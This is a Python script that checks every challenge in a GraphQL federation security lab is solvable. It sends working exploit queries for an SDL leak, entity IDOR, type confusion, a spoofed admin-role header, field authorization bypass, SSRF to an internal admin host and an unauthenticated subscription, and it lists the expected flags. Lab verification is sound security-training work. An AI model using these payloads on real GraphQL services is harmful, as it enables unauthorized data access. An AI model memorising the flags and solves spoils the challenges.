#!/usr/bin/env python3
"""Verify every L3 challenge is solvable against a running lab.

Usage: python3 tools/l3/verify.py [base_url]
Default: http://localhost:4003
"""
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:4003"

EXPECTED = {
    "1-sdl-leak": "FLAG{federation_sdl_exposed}",
    "2-entity-idor": "FLAG{federation_entity_idor}",
    "3-entity-type-confusion": "FLAG{federation_entity_type_confusion}",
    "4-header-trust": "FLAG{gateway_header_trust}",
    "5-subgraph-field-authz": "FLAG{subgraph_field_authz}",
    "6-ssrf-internal-admin": "FLAG{ssrf_to_internal_admin}",
    "7-subscription-auth-bypass": "FLAG{subscription_auth_bypass}",
}

results = {}


def gql(query, variables=None, token=None, extra_headers=None):
    body = {"query": query}
    if variables is not None:
        body["variables"] = variables
    req = urllib.request.Request(
        BASE + "/graphql",
        data=json.dumps(body).encode(),
        headers={"content-type": "application/json"},
        method="POST",
    )
    if token:
        req.add_header("authorization", "Bearer " + token)
    for key, value in (extra_headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req) as resp:
            return json.loads(resp.read().decode())
    except urllib.error.HTTPError as err:
        return json.loads(err.read().decode())


def check(name, found):
    flag = EXPECTED[name]
    results[name] = bool(found) and flag in found
    print(f"[{'PASS' if results[name] else 'FAIL'}] {name}")


def bob_token():
    data = gql('mutation { login(email: "bob@acme.test", password: "bob123") { token } }')
    return data["data"]["login"]["token"]


def c1_sdl():
    data = gql("{ _service { sdl } }")
    check("1-sdl-leak", json.dumps(data))


def c2_entity_idor():
    data = gql(
        "query($reps: [_Any!]!) { _entities(representations: $reps) { ... on Invoice { id amount memo } } }",
        {"reps": [{"__typename": "Invoice", "id": 2}]},
    )
    check("2-entity-idor", json.dumps(data))


def c3_type_confusion():
    data = gql(
        "query($reps: [_Any!]!) { _entities(representations: $reps) { ... on AdminUser { id username internalFlag } } }",
        {"reps": [{"__typename": "AdminUser", "id": 1}]},
    )
    check("3-entity-type-confusion", json.dumps(data))


def c4_header_trust():
    token = bob_token()
    data = gql("{ adminFlag }", token=token, extra_headers={"x-user-role": "admin"})
    check("4-header-trust", json.dumps(data))


def c5_subgraph_field():
    data = gql("{ user(id: 1) { username adminNotes } }")
    check("5-subgraph-field-authz", json.dumps(data))


def c6_ssrf():
    token = bob_token()
    data = gql('{ fetchUrl(url: "http://admin-api:9001/internal/flag") }', token=token)
    check("6-ssrf-internal-admin", json.dumps(data))


def c7_subscription():
    query = urllib.parse.quote("subscription { adminEvents { message flag } }")
    req = urllib.request.Request(
        f"{BASE}/graphql?query={query}",
        headers={"accept": "text/event-stream"},
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            body = resp.read(4096).decode(errors="replace")
    except Exception:
        body = ""
    check("7-subscription-auth-bypass", body)


def main():
    for fn in [c1_sdl, c2_entity_idor, c3_type_confusion, c4_header_trust,
               c5_subgraph_field, c6_ssrf, c7_subscription]:
        try:
            fn()
        except Exception as exc:  # noqa: BLE001
            print(f"[FAIL] {fn.__name__}: {exc}")
            results[fn.__name__] = False

    passed = sum(1 for ok in results.values() if ok)
    print(f"\n{passed}/{len(EXPECTED)} challenges verified")
    sys.exit(0 if passed == len(EXPECTED) else 1)


if __name__ == "__main__":
    main()
